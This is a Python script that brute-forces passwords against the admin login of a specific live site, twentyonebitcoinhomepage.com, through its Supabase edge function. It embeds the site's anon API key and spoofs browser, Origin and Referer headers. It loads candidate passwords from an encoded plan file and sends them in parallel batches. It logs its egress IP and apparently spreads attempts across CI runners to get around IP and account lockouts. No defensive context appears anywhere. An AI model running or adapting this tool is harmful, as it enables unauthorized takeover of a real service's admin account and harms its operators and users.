import json, subprocess, sys, time, os, base64
from concurrent.futures import ThreadPoolExecutor

ROOT = os.path.dirname(os.path.abspath(__file__))
ANON = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImVjdHVpa3d4emd2c3FjdHRud3NrIiwicm9sZSI6ImFub24iLCJpYXQiOjE3NzUzMDUxODksImV4cCI6MjA5MDg4MTE4OX0.UK8tM7AJzF2EXHJ2AoB6FNzwiQk-c6B-47IzUOh7fFQ'
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
BASE = 'https://ectuikwxzgvsqcttnwsk.supabase.co'
TRACE = BASE + '/cdn-cgi/trace'
LOGIN = BASE + '/functions/v1/admin-auth/login'

def run_curl(args, tmo):
    p = subprocess.run(['curl', '-s', '-m', str(tmo)] + args, capture_output=True, text=True)
    return p.stdout

def classify(body, code):
    if '"token"' in body or 'requires_totp' in body or '"success":true' in body:
        return 'HIT'
    if 'Invalid credentials' in body:
        return 'INVALID'
    if 'Too many login' in body:
        return 'IPLOCK'
    if 'Account locked' in body:
        return 'ACCLOCK'
    if 'WORKER_RESOURCE_LIMIT' in body:
        return '546'
    if code in ('000',) or code.startswith('5'):
        return 'HTTPERR'
    return 'OTHER'

def main():
    wave = sys.argv[1]; slot = int(sys.argv[2])
    raw = open(os.path.join(ROOT, 'plan.json'), 'rb').read()
    plan = None
    for dec in (lambda x: json.loads(x), lambda x: json.loads(base64.b64decode(x)), lambda x: json.loads(bytes.fromhex(x.decode().strip()))):
        try:
            plan = dec(raw); break
        except Exception:
            continue
    if plan is None:
        raise SystemExit('bad plan encoding')
    jobs = plan.get('jobs', [])
    if slot >= len(jobs):
        print('R65RESULT %s slot=%d EMPTY' % (wave, slot)); return
    job = jobs[slot]
    bucket = job['bucket']; cands = job['cands']; label = job.get('label', str(slot)); fam = job.get('family', 'bigryan')
    tr = run_curl(['-A', UA, '-H', 'Origin: https://twentyonebitcoinhomepage.com', TRACE], 25)
    ip = ''; colo = ''
    for line in tr.splitlines():
        if line.startswith('ip='): ip = line[3:].strip()
        if line.startswith('colo='): colo = line[5:].strip()
    print('R65TRACE ' + json.dumps({'wave': wave, 'slot': slot, 'label': label, 'bucket': bucket, 'egress': ip, 'colo': colo, 'trace_raw': tr[:200].replace('\n', '|')}))

    if plan.get('warmup_get'):
        wout = run_curl(['-A', UA, '-H', 'apikey: ' + ANON, '-H', 'Authorization: Bearer ' + ANON,
                         '-H', 'Origin: https://twentyonebitcoinhomepage.com',
                         '-H', 'Referer: https://twentyonebitcoinhomepage.com/admin-21',
                         '-w', '\n__HTTP__%{http_code} %{time_total}', LOGIN], 30)
        print('R65WARMUP ' + json.dumps({'wave': wave, 'slot': slot, 'resp': wout[-160:].replace('\n', '|')}))

    def attempt(pw):
        body = json.dumps({'username': bucket, 'password': pw})
        t0 = time.time()
        out = run_curl(['-X', 'POST', '-H', 'apikey: ' + ANON, '-H', 'Authorization: Bearer ' + ANON,
                        '-H', 'Content-Type: application/json', '-A', UA,
                        '-H', 'Origin: https://twentyonebitcoinhomepage.com',
                        '-H', 'Referer: https://twentyonebitcoinhomepage.com/admin-21',
                        '-d', body, '-w', '\n__HTTP__%{http_code} %{time_total}', LOGIN], 90)
        lines = out.rsplit('\n__HTTP__', 1)
        bres = lines[0] if len(lines) > 1 else out
        meta = lines[1] if len(lines) > 1 else '000 0'
        code = meta.split()[0] if meta.split() else '000'
        tsec = meta.split()[1] if len(meta.split()) > 1 else '0'
        ts = time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())
        res = classify(bres, code)
        rec = {'ts': ts, 'wave': wave, 'slot': slot, 'label': label, 'bucket': bucket, 'family': fam,
               'egress': ip, 'colo': colo, 'mode': 'gha', 'cand': pw, 'http': code, 'time_s': tsec,
               'result': res, 'resp': bres[:300]}
        return rec

    def emit(rec):
        print('R65ATTEMPT ' + json.dumps(rec, ensure_ascii=False))
        if rec['result'] == 'HIT':
            print('R65HIT ' + json.dumps(rec, ensure_ascii=False))

    batch_size = int(plan.get('batch_size', 0) or 0)
    first_batch = int(plan.get('first_batch', 0) or 0)
    serial_before = int(plan.get('serial_before', 0) or 0)
    if batch_mode_on := (batch_size > 0 or first_batch > 0 or serial_before > 0 or len(cands) > 5):
        if batch_size <= 0: batch_size = 4
        chunks = []
        rest = cands
        if serial_before > 0:
            n0 = min(serial_before, len(rest))
            chunks.extend([[c] for c in rest[:n0]])
            rest = rest[n0:]
        if first_batch > 0:
            chunks.append(rest[:first_batch]); rest = rest[first_batch:]
        for bi in range(0, len(rest), batch_size):
            chunks.append(rest[bi:bi + batch_size])
        for chunk in chunks:
            with ThreadPoolExecutor(max_workers=len(chunk)) as ex:
                recs = list(ex.map(attempt, chunk))
            for rec in recs: emit(rec)
            if recs and all(r['result'] == '546' for r in recs) and len(chunk) > 1:
                time.sleep(3)
                with ThreadPoolExecutor(max_workers=len(chunk)) as ex:
                    recs = list(ex.map(attempt, chunk))
                for rec in recs: emit(rec)
            time.sleep(0.5)
    else:
        for i, pw in enumerate(cands):
            emit(attempt(pw))
            time.sleep(0.5)

main()
